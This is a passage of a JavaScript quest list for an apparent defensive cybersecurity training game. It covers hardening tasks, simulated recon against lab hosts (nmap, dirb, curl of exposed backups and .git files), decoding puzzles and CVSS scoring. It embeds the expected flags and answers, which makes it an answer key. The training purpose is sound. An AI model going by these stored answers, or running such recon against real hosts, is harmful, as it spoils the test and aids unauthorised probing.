    '[FORENSICS LAB] Inspect "/lab/evidence/yara_sigma_soc.txt" via "grep YARA yara_sigma_soc.txt" and submit the exact FS{...} flag embedded in Rule #1!',
    ['fs{yara_elf_rule}'],
    'Run: grep YARA yara_sigma_soc.txt', 'grep',
    'YARA enables deterministic binary and memory pattern hunting across endpoints and upload gateways.',
    { category: 'Forensics' }),

  makeQuest(96, 'elite', 'Malware Forensics', 'Sigma SIEM YAML Detection Verification',
    '[FORENSICS LAB] Inspect "/lab/evidence/yara_sigma_soc.txt" via "grep SIGMA yara_sigma_soc.txt" and submit the exact FS{...} flag embedded in Rule #2!',
    ['fs{sigma_siem_yaml}'],
    'Run: grep SIGMA yara_sigma_soc.txt', 'grep',
    'Sigma writes portable vendor-neutral SIEM detection rules compiling to Splunk, Elastic, and Wazuh.',
    { category: 'Forensics' }),

  makeQuest(97, 'elite', 'Network Hardening', 'Live HTTP/2 CL.TE Request Smuggling Fix',
    '[⚡ LIVE ACTION] Inspect "pcap http_smuggle.pcap" — catch the CL.TE desync smuggling GET /admin-flag! Eliminate HTTP/1.1 desync LIVE via "patch smuggle http2"!',
    ['fs{clte_http2_fix}', 'fs{patch_smuggle_h2}'],
    'Step 1: pcap http_smuggle.pcap  |  Step 2: patch smuggle http2', 'patch',
    'Running binary-framed HTTP/2 end-to-end and rejecting ambiguous CL+TE headers eliminates smuggling.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+smuggle\\s+http2$'], actionExample: 'patch smuggle http2' }),

  makeQuest(98, 'elite', 'Cloud Hardening', 'Live Cloudflare Authenticated Origin Pulls (mTLS)',
    '[⚡ LIVE ACTION] Stop origin-IP WAF bypass attacks by enforcing Cloudflare mTLS client certificates on origin TCP/443 LIVE via "patch cloudflare aop"!',
    ['fs{patch_cf_aop}'],
    'Execute live command: patch cloudflare aop', 'patch',
    'Authenticated Origin Pulls + firewalling TCP/443 strictly to proxy IP ranges defeat origin bypass.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cloudflare\\s+aop$'], actionExample: 'patch cloudflare aop' }),

  makeQuest(99, 'elite', 'Network Forensics', 'CIDR /27 Last Usable Host Containment',
    '[NETWORK LAB] Ransomware beacon originated at 10.99.240.142/27. Run "cidr 10.99.240.142/27" and submit the exact LAST usable host IP (broadcast - 1)!',
    ['10.99.240.158'],
    'Run: cidr 10.99.240.142/27 — subtract 1 from the Broadcast IP (10.99.240.159 -> 10.99.240.158)!', 'cidr',
    'Exact subnet containment halts lateral ransomware spread without knocking adjacent segments offline.',
    { category: 'Misc' }),

  makeQuest(100, 'elite', 'SOC & Crypto', 'Quad-Stage Elite Boss (JWT -> XOR -> Rev -> B64)',
    `[CRYPTO BOSS] Combine 4 offline tools on this live artifact! JWT: "${b64url({ alg: 'EdDSA', tier: 'ELITE' })}.${b64url({ op: 'CTF-100', payload: xorHex(rev(b64('FS{GRANDMASTER_100_BOSS}')), 0x2F) })}.verified". Chain: jwtdec -> xor 0x2F <payload> -> rev -> b64dec!`,
    ['fs{grandmaster_100_boss}'],
    'Chain: jwtdec <tok> -> xor 0x2F <payload> -> rev <out> -> b64dec <out>', 'jwtdec',
    'Multi-stage cryptographic recovery proves disciplined end-to-end blue-team analytical skill!',
    { category: 'Crypto' }),

  /* ==================== +20 LIVE DEFENSIVE OPERATIONS (101 - 120) ==================== */
  makeQuest(101, 'easy', 'Account Defense', 'Live Phishing-Resistant FIDO2 MFA Upgrade',
    '[⚡ LIVE ACTION] AiTM phishing proxies intercept SMS & TOTP codes. Upgrade operator authentication to hardware-bound FIDO2/WebAuthn passkeys LIVE via "patch mfa fido2"!',
    ['fs{patch_mfa_fido2}'],
    'Execute live command: patch mfa fido2', 'patch',
    'FIDO2/WebAuthn cryptographically binds login to the real TLS domain, defeating phishing proxies completely.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+mfa\\s+fido2$'], actionExample: 'patch mfa fido2' }),

  makeQuest(102, 'easy', 'Database Defense', 'Live PostgreSQL Loopback Binding Hardening',
    '[⚡ LIVE ACTION] Run "ss -tulnp" — PostgreSQL is exposed publicly on 0.0.0.0:5432! Bind it strictly to 127.0.0.1 LIVE via "patch postgres bind=127.0.0.1"!',
    ['fs{patch_pg_bind}'],
    'Step 1: ss -tulnp  |  Step 2: patch postgres bind=127.0.0.1', 'patch',
    'Binding databases strictly to 127.0.0.1 or a private WireGuard interface eliminates direct internet DB attacks.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+postgres\\s+bind=127\\.0\\.0\\.1$'], actionExample: 'patch postgres bind=127.0.0.1' }),

  makeQuest(103, 'easy', 'Webserver Defense', 'Live Exposed .git Directory Block',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.50.90/.git/HEAD" — private repo metadata is publicly readable! Seal dot-directories LIVE via "patch nginx deny-git"!',
    ['fs{git_head_exposed_90}', 'fs{patch_nginx_denygit}'],
    'Step 1: curl http://10.10.50.90/.git/HEAD  |  Step 2: patch nginx deny-git', 'patch',
    'Always deny public HTTP access to hidden dotfiles (/.git) and never deploy .git folders to webroot.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+deny-git$'], actionExample: 'patch nginx deny-git' }),

  makeQuest(104, 'easy', 'Account Defense', 'Live SIM-Swap SMS 2FA Elimination',
    '[⚡ LIVE ACTION] Eliminate carrier SIM-swap account hijacking by replacing SMS 2FA with TOTP/FIDO2 LIVE via "patch sim-swap totp-fido2"!',
    ['fs{patch_simswap}'],
    'Execute live command: patch sim-swap totp-fido2', 'patch',
    'Never rely on SMS as primary 2FA for banking, email, or developer accounts — use hardware FIDO2 or TOTP.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+sim-swap\\s+totp-fido2$'], actionExample: 'patch sim-swap totp-fido2' }),

  makeQuest(105, 'easy', 'Backup Defense', 'Live Ransomware-Proof Immutable 3-2-1 Lock',
    '[⚡ LIVE ACTION] Lock offsite 3-2-1 backups into append-only WORM immutable storage so ransomware cannot wipe snapshots LIVE via "patch backup immutable"!',
    ['fs{patch_backup_worm}'],
    'Execute live command: patch backup immutable', 'patch',
    'Immutable/air-gapped 3-2-1 backups guarantee clean recovery from ransomware without ever paying extortion.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+backup\\s+immutable$'], actionExample: 'patch backup immutable' }),

  makeQuest(106, 'normal', 'Database Defense', 'Live PostgreSQL SCRAM-SHA-256 Upgrade',
    '[⚡ LIVE ACTION] Inspect "/etc/postgresql/pg_hba.conf" ("cat /etc/postgresql/pg_hba.conf") — legacy md5 auth is active! Upgrade LIVE via "patch postgres scram-sha-256"!',
    ['fs{pg_scram_256}', 'fs{patch_pg_scram}'],
    'Step 1: cat /etc/postgresql/pg_hba.conf  |  Step 2: patch postgres scram-sha-256', 'patch',
    'Enforcing scram-sha-256 plus hostssl in pg_hba.conf protects database credentials cleanly.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+postgres\\s+scram-sha-256$'], actionExample: 'patch postgres scram-sha-256' }),

  makeQuest(107, 'normal', 'Webserver Defense', 'Live Nginx Edge Rate-Limiting Deployment',
    '[⚡ LIVE ACTION] Inspect "/etc/nginx/nginx.conf" — limit_req_zone is missing! Deploy per-IP edge rate limiting LIVE via "patch nginx rate-limit"!',
    ['fs{patch_nginx_ratelimit}'],
    'Execute live command: patch nginx rate-limit', 'patch',
    'Pairing limit_req_zone with burst/nodelay stops brute-force floods before requests ever reach your database.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+rate-limit$'], actionExample: 'patch nginx rate-limit' }),

  makeQuest(108, 'normal', 'Account Defense', 'Live Rogue OAuth Connected Apps Revocation',
    '[⚡ LIVE ACTION] A trojanized third-party analytics app retained OAuth refresh tokens after a password reset! Revoke rogue OAuth tokens LIVE via "patch oauth revoke-apps"!',
    ['fs{patch_oauth_revoke}'],
    'Execute live command: patch oauth revoke-apps', 'patch',
    'After any account compromise, rotate passwords, log out all sessions, AND revoke every untrusted OAuth app!',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+oauth\\s+revoke-apps$'], actionExample: 'patch oauth revoke-apps' }),

  makeQuest(109, 'normal', 'Anti-Scam Defense', 'Live DMARC Reject Email Spoofing Lock',
    '[⚡ LIVE ACTION] Enforce strict DMARC p=reject + SPF/DKIM alignment to block CEO/vendor BEC spoofing LIVE via "patch email dmarc=reject"!',
    ['fs{patch_email_dmarc}'],
    'Execute live command: patch email dmarc=reject', 'patch',
    'Always verify urgent payment changes via out-of-band phone callback AND enforce DMARC p=reject.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+email\\s+dmarc=reject$'], actionExample: 'patch email dmarc=reject' }),

  makeQuest(110, 'normal', 'Database Defense', 'Live Redis Loopback Bind Lock',
    '[⚡ LIVE ACTION] Inspect "/etc/redis/redis.conf" ("cat /etc/redis/redis.conf") — Redis is bound to 0.0.0.0:6379! Bind it strictly to loopback LIVE via "patch redis bind=127.0.0.1"!',
    ['fs{redis_bind_loopback}', 'fs{patch_redis_bind}'],
    'Step 1: cat /etc/redis/redis.conf  |  Step 2: patch redis bind=127.0.0.1', 'patch',
    'Unauthenticated Redis on 0.0.0.0:6379 is hijacked within minutes — always bind to 127.0.0.1.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+redis\\s+bind=127\\.0\\.0\\.1$'], actionExample: 'patch redis bind=127.0.0.1' }),

  makeQuest(111, 'hard', 'Webserver Defense', 'Live Uploads PHP Execution Block',
    '[⚡ LIVE ACTION] Inspect "/etc/nginx/nginx.conf" — /uploads/ forwards files to PHP FastCGI (webshell RCE risk!). Disable script execution in /uploads/ LIVE via "patch nginx no-exec-uploads"!',
    ['fs{patch_nginx_noexec}'],
    'Step 1: cat /etc/nginx/nginx.conf  |  Step 2: patch nginx no-exec-uploads', 'patch',
    'Serve user uploads strictly as static files outside webroot with script execution completely disabled.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+no-exec-uploads$'], actionExample: 'patch nginx no-exec-uploads' }),

  makeQuest(112, 'hard', 'Database Defense', 'Live Redis ACL & requirepass Lock',
    '[⚡ LIVE ACTION] In "/etc/redis/redis.conf", requirepass is commented out! Enforce strong Redis ACL authentication LIVE via "patch redis requirepass=on"!',
    ['fs{patch_redis_pass}'],
    'Execute live command: patch redis requirepass=on', 'patch',
    'Enable Redis requirepass/ACLs and disable dangerous commands like FLUSHALL and CONFIG.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+redis\\s+requirepass(=on)?$'], actionExample: 'patch redis requirepass=on' }),

  makeQuest(113, 'hard', 'Account Defense', 'Live Infostealer Session Cookie Revocation',
    '[⚡ LIVE ACTION] An infostealer hijacked active browser session cookies! Invalidate all active session tokens globally LIVE via "patch session revoke-all"!',
    ['fs{patch_session_revoke}'],
    'Execute live command: patch session revoke-all', 'patch',
    'Reinstalling clean OS + signing out ALL active sessions + rotating credentials defeats cookie infostealers.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+session\\s+revoke-all$'], actionExample: 'patch session revoke-all' }),

  makeQuest(114, 'hard', 'Web Hardening', 'Live XML Parser DTD Disabling',
    '[⚡ LIVE ACTION] Earlier "grep ENTITY /var/log/waf.log" caught an XXE attack! Disable external DTD resolution in the XML parser LIVE via "patch xml disable-dtd"!',
    ['fs{patch_xml_nodtd}'],
    'Execute live command: patch xml disable-dtd', 'patch',
    'Disabling DTD/DOCTYPE declarations in XML parsers eliminates XXE file-disclosure bugs completely.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+xml\\s+disable-dtd$'], actionExample: 'patch xml disable-dtd' }),

  makeQuest(115, 'hard', 'AppSec Defense', 'Live Second-Order SQLi Parameterization',
    '[⚡ LIVE ACTION] Inspect "/opt/app/sql_report.py" ("cat /opt/app/sql_report.py") — nightly_report() concatenates DB values into raw SQL! Convert it to parameterized queries LIVE via "patch sql parameterized"!',
    ['fs{sql_param_safe}', 'fs{patch_sql_param}'],
    'Step 1: cat /opt/app/sql_report.py  |  Step 2: patch sql parameterized', 'patch',
    'Treat data read back from your own database as untrusted and parameterize every SQL statement.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+sql\\s+parameterized$'], actionExample: 'patch sql parameterized' }),

  makeQuest(116, 'elite', 'Database Defense', 'Live Database TDE + KMS Key Separation',
    '[⚡ LIVE ACTION] Protect raw volume snapshots and physical backups with Transparent Data Encryption backed by a separate KMS/HSM LIVE via "patch db tde-kms"!',
    ['fs{patch_db_tdekms}'],
    'Execute live command: patch db tde-kms', 'patch',
    'Separating KMS encryption keys from encrypted database backups renders stolen disk snapshots unreadable.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+db\\s+tde-kms$'], actionExample: 'patch db tde-kms' }),

  makeQuest(117, 'elite', 'Cloud & IAM', 'Live Just-In-Time (JIT) Admin Elevation',
    '[⚡ LIVE ACTION] Eliminate 24/7 standing Administrator roles by enforcing time-bound Just-In-Time elevation LIVE via "patch iam jit"!',
    ['fs{patch_iam_jit}'],
    'Execute live command: patch iam jit', 'patch',
    'JIT elevation shrinks standing privilege exposure from 365 days/year down to minutes.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+iam\\s+jit$'], actionExample: 'patch iam jit' }),

  makeQuest(118, 'elite', 'Web & AppSec', 'Live Payment Webhook HMAC Verification',
    '[⚡ LIVE ACTION] Inspect "/opt/app/stripe_hook.js" ("cat /opt/app/stripe_hook.js") — Stripe-Signature is unchecked! Enforce raw-body timingSafeEqual HMAC verification LIVE via "patch webhook hmac-verify"!',
    ['fs{patch_webhook_hmac}'],
    'Step 1: cat /opt/app/stripe_hook.js  |  Step 2: patch webhook hmac-verify', 'patch',
    'Verify raw-body HMAC signatures with constant-time comparison and replay timestamp windows.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+webhook\\s+hmac-verify$'], actionExample: 'patch webhook hmac-verify' }),

  makeQuest(119, 'elite', 'Web & AppSec', 'Live TOCTOU Giftcard Race Condition Lock',
    '[⚡ LIVE ACTION] In "/opt/app/stripe_hook.js", /redeem-giftcard suffers a concurrent double-spend race! Add atomic conditional row locking LIVE via "patch race atomic-tx"!',
    ['fs{patch_race_atomic}'],
    'Execute live command: patch race atomic-tx', 'patch',
    'Database-level unique constraints or atomic conditional UPDATE ... WHERE used=false prevent double-spend races.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+race\\s+atomic-tx$'], actionExample: 'patch race atomic-tx' }),

  makeQuest(120, 'elite', 'Blue Team Ops', 'Live Infected Endpoint EDR Network Isolation',
    '[⚡ LIVE ACTION] EDR sensor on lab-soc-10 flagged active certutil staging! Isolate the host while preserving RAM & EDR telemetry LIVE via "isolate lab-soc-10"!',
    ['fs{isolated_lab_soc_10}'],
    'Execute live command: isolate lab-soc-10', 'isolate',
    'EDR host isolation cuts attacker C2 and lateral spread instantly without destroying volatile memory evidence.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^(isolate|patch\\s+edr\\s+isolate)\\s*(lab-soc-10|10\\.10\\.60\\.55)?$'], actionExample: 'isolate lab-soc-10' }),

  /* ==================== CYBER-RANGE VIRTUAL BOXES CHAIN (121 - 135) ==================== */
  makeQuest(121, 'easy', 'Cyber Range // lab-vault-01', 'Box #1 Stage 1: Nmap + Dirb + Robots Recon',
    '[WEB RECON] Target [10.10.14.11 // lab-vault-01]: Run "nmap 10.10.14.11" -> "dirb 10.10.14.11" -> "curl http://10.10.14.11/robots.txt" to uncover the disallowed backup filename!',
    ['lab_vault_env.bak', '/backup/lab_vault_env.bak'],
    'Chain: nmap 10.10.14.11 -> curl http://10.10.14.11/robots.txt', 'nmap',
    'Never list sensitive backup paths in robots.txt; reconnaissance tools inspect robots.txt first.',
    { category: 'Web' }),

  makeQuest(122, 'easy', 'Cyber Range // lab-vault-01', 'Box #1 Stage 2: Live Curl Backup Extraction',
    '[WEB RECON] Fetch the exposed backup live via "curl http://10.10.14.11/backup/lab_vault_env.bak" and decode VAULT_FOOTHOLD_B64 using "b64dec" to capture the user flag!',
    ['fs{vault_foothold_01}', 'vault_foothold_01'],
    'Chain: curl http://10.10.14.11/backup/lab_vault_env.bak -> b64dec <token>', 'curl',
    'Backup files (.bak/.old/.swp) left inside webroots download raw secrets as plaintext.',
    { category: 'Web' }),

  makeQuest(123, 'easy', 'Cyber Range // lab-vault-01', 'Box #1 Stage 3: Live .env Permission Seal (chmod 400)',
    '[⚡ LIVE ACTION] Inspect "ls -la ~" — your local ".env" file is mode 0644! Seal it strictly to owner read-only (r--------) LIVE via "chmod 400 ~/.env"!',
    ['fs{env_locked_400}'],
    'Execute live command: chmod 400 ~/.env', 'chmod',
    'Moving secrets outside webroot and locking them with chmod 400 prevents accidental disclosure.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^chmod\\s+0?400\\s+(~|\\$home|/home/analyst)?/?\\.env$'], actionExample: 'chmod 400 ~/.env' }),

  makeQuest(124, 'normal', 'Cyber Range // lab-api-03', 'Box #2 Stage 1: Live Swagger API Enumeration',
    '[WEB RECON] Target [10.10.20.22 // lab-api-03]: Run "dirb 10.10.20.22" then "curl http://10.10.20.22/swagger.json" to uncover the exposed internal API flag!',
    ['fs{swagger_leak_2022}', '/api/v1/internal/invoices'],
    'Chain: dirb 10.10.20.22 -> curl http://10.10.20.22/swagger.json', 'curl',
    'Disable public Swagger/OpenAPI documentation in production or require internal VPN authentication.',
    { category: 'Web' }),

  makeQuest(125, 'normal', 'Cyber Range // lab-api-03', 'Box #2 Stage 2: Live BOLA / IDOR Header Extraction',
    '[WEB RECON] Probe "curl -i http://10.10.20.22/api/v1/internal/invoices?id=1001" — inspect the response header X-BOLA-Artifact-Hex and decode it with "hex2txt"!',
    ['fs{api_bola_patched}', 'api_bola_patched'],
    'Chain: curl -i http://10.10.20.22/api/v1/internal/invoices?id=1001 -> hex2txt <hex>', 'curl',
    'Broken Object Level Authorization (OWASP API1) requires strict server-side tenant ownership checks.',
    { category: 'Web' }),

  makeQuest(126, 'normal', 'Cyber Range // lab-api-03', 'Box #2 Stage 3: Live JWT Audience Claim Pinning',
    '[⚡ LIVE ACTION] Prevent cross-service JWT token replay against lab-api-03 by enforcing audience claim validation LIVE via "patch jwt check-aud"!',
    ['fs{patch_jwt_aud}'],
    'Execute live command: patch jwt check-aud', 'patch',
    'Always validate iss, aud, exp, and pinned cryptographic algorithms on every microservice.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+jwt\\s+check-aud$'], actionExample: 'patch jwt check-aud' }),

  makeQuest(127, 'normal', 'Cyber Range // lab-cloud-05', 'Box #3 Stage 1: Cloud IAM Wildcard Policy Audit',
    '[FORENSICS LAB] Inspect "cat lab_cloud_iam.json" — find the overly permissive wildcard Action & extract its AuditFlag!',
    ['fs{iam_wildcard_s3}', 's3:*'],
    'Run: cat lab_cloud_iam.json', 'cat',
    'Replace wildcard IAM permissions like s3:* on Resource:* with explicit least-privilege bucket ARNs.',
    { category: 'Forensics' }),

  makeQuest(128, 'hard', 'Cyber Range // lab-cloud-05', 'Box #3 Stage 2: Live SSRF IP Pinning Defense',
    '[⚡ LIVE ACTION] Defeat DNS-rebinding SSRF bypasses (TTL=0 switching to 127.0.0.1) by resolving once and pinning the verified public IP LIVE via "patch ssrf pin-ip"!',
    ['fs{patch_ssrf_pinip}'],
    'Execute live command: patch ssrf pin-ip', 'patch',
    'Pinning the validated public IP in the outbound socket and blocking RFC1918/loopback CIDRs defeats DNS rebinding.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+ssrf\\s+pin-ip$'], actionExample: 'patch ssrf pin-ip' }),

  makeQuest(129, 'hard', 'Cyber Range // lab-cloud-05', 'Box #3 Stage 3: XOR Cloud Recovery Keystream',
    `[CRYPTO LAB] Decrypt lab-cloud-05's XORed IAM recovery artifact (key 0x3C): "${xorHex('FS{CLOUD_ZERO_TRUST}', 0x3c)}" via "xor 0x3c <hex>"!`,
    ['fs{cloud_zero_trust}', 'cloud_zero_trust'],
    'Run: xor 0x3c <hex bytes>', 'xor',
    'Store cloud recovery secrets strictly inside hardware-backed KMS/HSM envelopes, never XOR blobs.',
    { category: 'Crypto' }),

  makeQuest(130, 'hard', 'Cyber Range // lab-k8s-07', 'Box #4 Stage 1: Live Privileged Pod Remediation',
    '[⚡ LIVE ACTION] Inspect "/opt/app/k8s-pod.yaml" ("cat /opt/app/k8s-pod.yaml") — privileged:true grants host root! Disable it LIVE via "patch k8s privileged=false"!',
    ['fs{patch_k8s_nopriv}'],
    'Step 1: cat /opt/app/k8s-pod.yaml  |  Step 2: patch k8s privileged=false', 'patch',
    'Enforce Kubernetes Pod Security Standards (Restricted) and forbid privileged containers.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+k8s\\s+privileged=false$'], actionExample: 'patch k8s privileged=false' }),

  makeQuest(131, 'hard', 'Cyber Range // lab-k8s-07', 'Box #4 Stage 2: Live HostPath Volume Removal',
    '[⚡ LIVE ACTION] Inside "/opt/app/k8s-pod.yaml", hostPath: "/" mounts the node filesystem! Remove hostPath LIVE via "patch k8s drop-hostpath"!',
    ['fs{patch_k8s_nohostpath}'],
    'Execute live command: patch k8s drop-hostpath', 'patch',
    'Block hostPath mounts via admission policies so pods cannot read node /etc or kubelet keys.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+k8s\\s+drop-hostpath$'], actionExample: 'patch k8s drop-hostpath' }),

  makeQuest(132, 'hard', 'Cyber Range // lab-k8s-07', 'Box #4 Stage 3: Live Immutable RootFS Lock',
    '[⚡ LIVE ACTION] Stop post-exploitation droppers inside lab-k8s-07 by enforcing readOnlyRootFilesystem LIVE via "patch k8s readonly-rootfs"!',
    ['fs{patch_k8s_rofs}'],
    'Execute live command: patch k8s readonly-rootfs', 'patch',
    'readOnlyRootFilesystem:true + runAsNonRoot:true breaks in-container webshell staging.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+k8s\\s+readonly-rootfs$'], actionExample: 'patch k8s readonly-rootfs' }),

  makeQuest(133, 'elite', 'Cyber Range // lab-soc-10', 'Box #5 Stage 1: EDR LOLBin Process Tree Hunt',
    '[FORENSICS LAB] Inspect "cat lab_soc_edr.log" — identify the abused Windows LOLBin spawned by w3wp.exe and capture its FS{...} tag!',
    ['fs{lolbin_certutil}', 'certutil', 'certutil.exe'],
    'Run: cat lab_soc_edr.log', 'cat',
    'Monitoring LOLBins (certutil, mshta, curl/wget spawned by web servers) catches fileless staging early.',
    { category: 'Forensics' }),

  makeQuest(134, 'elite', 'Cyber Range // lab-soc-10', 'Box #5 Stage 2: Triple-Layer EDR Exfil Unwrap',
    '[CRYPTO/DFIR LAB] From "cat lab_soc_edr.log", extract exfil_dns_hex and chain 3 offline tools: hex2txt -> rev -> b64dec to capture the flag!',
    ['fs{soc_apex_hunt}', 'soc_apex_hunt'],
    'Chain: cat lab_soc_edr.log -> hex2txt <hex> -> rev <out> -> b64dec <out>', 'hex2txt',
    'Chaining CLI decoders offline keeps live incident indicators completely private.',
    { category: 'Crypto' }),

  makeQuest(135, 'elite', 'Cyber Range // lab-soc-10', 'Box #5 Stage 3: TLS Cert Cross-Host Attribution',
    '[OSINT/DFIR LAB] Inspect the shared rogue TLS certificate on lab-soc-10 using "tls-cert lab-soc-10.fs.local" to link all 5 incidents and capture the FS{...} attribution flag!',
    ['fs{tls_pivot_77}'],
    'Run: tls-cert lab-soc-10.fs.local', 'tls-cert',
    'Correlating passive TLS SANs and cert fingerprints links adversary infrastructure ethically.',
    { category: 'OSINT' }),

  /* ==================== 50 HANDS-ON BUG BOUNTY & CODEC LAB OPS (136 - 200) ==================== */
  makeQuest(136, 'easy', 'Bounty Triage Ops', 'Bounty #01: Live API Ownership Check Patch (IDOR)',
    '[⚡ LIVE ACTION] Bounty #B-01 proved tenant 1042 can view invoice #1001. Enforce server-side ownership checks LIVE via "patch api check-owner"!',
    ['fs{patch_api_owner}'],
    'Execute live command: patch api check-owner', 'patch',
    'Verify object ownership from the authenticated session token on every single API read/write.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+api\\s+check-owner$'], actionExample: 'patch api check-owner' }),

  makeQuest(137, 'easy', 'Bounty Triage Ops', 'Bounty #02: Live OAuth Exact Redirect Allowlist',
    '[⚡ LIVE ACTION] Bounty #B-02 demonstrated OAuth authorization-code theft via unvalidated redirect_uri. Enforce exact callback allowlisting LIVE via "patch oauth exact-redirect"!',
    ['fs{patch_oauth_redir}'],
    'Execute live command: patch oauth exact-redirect', 'patch',
    'OAuth providers must enforce exact string matching on registered redirect_uri values plus PKCE.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+oauth\\s+exact-redirect$'], actionExample: 'patch oauth exact-redirect' }),

  makeQuest(138, 'normal', 'Bounty Triage Ops', 'Bounty #03: Live Dangling CNAME Subdomain Recon',
    '[OSINT/WEB LAB] Query "dig promo.company.fs.local" to uncover the dangling cloud CNAME takeover record and capture its AUDIT_FLAG!',
    ['fs{dangling_cname_8821}'],
    'Run: dig promo.company.fs.local', 'dig',
    'Always delete DNS CNAME/A records BEFORE decommissioning external SaaS or cloud apps.',
    { category: 'OSINT' }),

  makeQuest(139, 'normal', 'Bounty Triage Ops', 'Bounty #04: Live GraphQL Introspection Recon & Lock',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.50.90/graphql" — schema introspection exposes InternalAdminReset! Disable introspection in production LIVE via "patch graphql introspection=off"!',
    ['fs{gql_introspect_90}', 'fs{patch_gql_nointro}'],
    'Step 1: curl http://10.10.50.90/graphql  |  Step 2: patch graphql introspection=off', 'patch',
    'Disable GraphQL introspection and enforce depth/cost limits plus field-level auth resolvers.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+graphql\\s+introspection=off$'], actionExample: 'patch graphql introspection=off' }),

  makeQuest(140, 'normal', 'Bounty Triage Ops', 'Bounty #05: Live JS Bundle Key Leak & Rotation',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.50.90/static/app.bundle.js" — a live storage secret leaked into frontend JS! Revoke & rotate the key FIRST LIVE via "patch git rotate-key"!',
    ['fs{js_bundle_key_9042}', 'fs{patch_rotate_key}'],
    'Step 1: curl http://10.10.50.90/static/app.bundle.js  |  Step 2: patch git rotate-key', 'patch',
    'Always revoke and rotate leaked keys BEFORE scrubbing Git/CDN caches.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+git\\s+rotate-key$'], actionExample: 'patch git rotate-key' }),

  makeQuest(141, 'normal', 'Bounty Triage Ops', 'Bounty #06: Live Web Cache Poisoning Header Audit',
    '[WEB RECON] Probe "curl -i http://10.10.35.60/" — spot the unkeyed X-Forwarded-Host reflection poisoning CDN responses and capture X-Cache-Flag!',
    ['fs{cache_poison_xfh}'],
    'Run: curl -i http://10.10.35.60/', 'curl',
    'Ignore unkeyed forwarding headers in HTML link generation or include them explicitly in CDN cache keys.',
    { category: 'Web' }),

  makeQuest(142, 'normal', 'Bounty Triage Ops', 'Bounty #07: Live CVSS v3.1 High-Severity Triage',
    '[BOUNTY LOGIC] Score a Race Condition financial double-spend using "cvss AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N" and submit the exact numeric Base Score!',
    ['5.3', '5.3 medium'],
    'Run: cvss AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N', 'cvss',
    'Calculating exact CVSS v3.1 vectors aligns bounty rewards and remediation SLAs objectively.',
    { category: 'Web' }),

  makeQuest(143, 'normal', 'Bounty Triage Ops', 'Bounty #08: Live CORS Header Flag Extraction',
    '[WEB RECON] Probe "curl -i http://10.10.50.90/api/me" and extract the exact X-CORS-Audit FS{...} flag showing cross-origin credential reflection!',
    ['fs{cors_reflect_creds}'],
    'Run: curl -i http://10.10.50.90/api/me', 'curl',
    'Comparing Origin against a strict static allowlist prevents cross-origin session theft.',
    { category: 'Web' }),

  makeQuest(144, 'hard', 'Bounty Triage Ops', 'Bounty #09: Live Mass Assignment DTO Projection Patch',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.20.22/api/public/comments" — raw DB models leak passwordHash & allow role mass assignment! Enforce strict DTO schemas LIVE via "patch api dto-projection"!',
    ['fs{api3_excess_data}', 'fs{patch_api_dto}'],
    'Step 1: curl http://10.10.20.22/api/public/comments  |  Step 2: patch api dto-projection', 'patch',
    'Strict allowlisted DTO schemas stop both Mass Assignment and Excessive Data Exposure (OWASP API3).',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+api\\s+dto-projection$'], actionExample: 'patch api dto-projection' }),

  makeQuest(145, 'hard', 'Bounty Triage Ops', 'Bounty #10: Live CVSS v3.1 XXE File-Read Triage',
    '[BOUNTY LOGIC] Score an unauthenticated XXE local file read using "cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N" and submit the exact numeric Base Score!',
    ['7.5', '7.5 high'],
    'Run: cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N', 'cvss',
    'Unauthenticated high-confidentiality file reads score 7.5 High under CVSS v3.1.',
    { category: 'Web' }),

  makeQuest(146, 'hard', 'Bounty Triage Ops', 'Bounty #11: Live API Admin RBAC Enforcement (BFLA)',
    '[⚡ LIVE ACTION] Regular users reached DELETE /api/admin/users/42 because admin role middleware was missing! Enforce deny-by-default RBAC LIVE via "patch api rbac-admin"!',
    ['fs{patch_api_rbac}'],
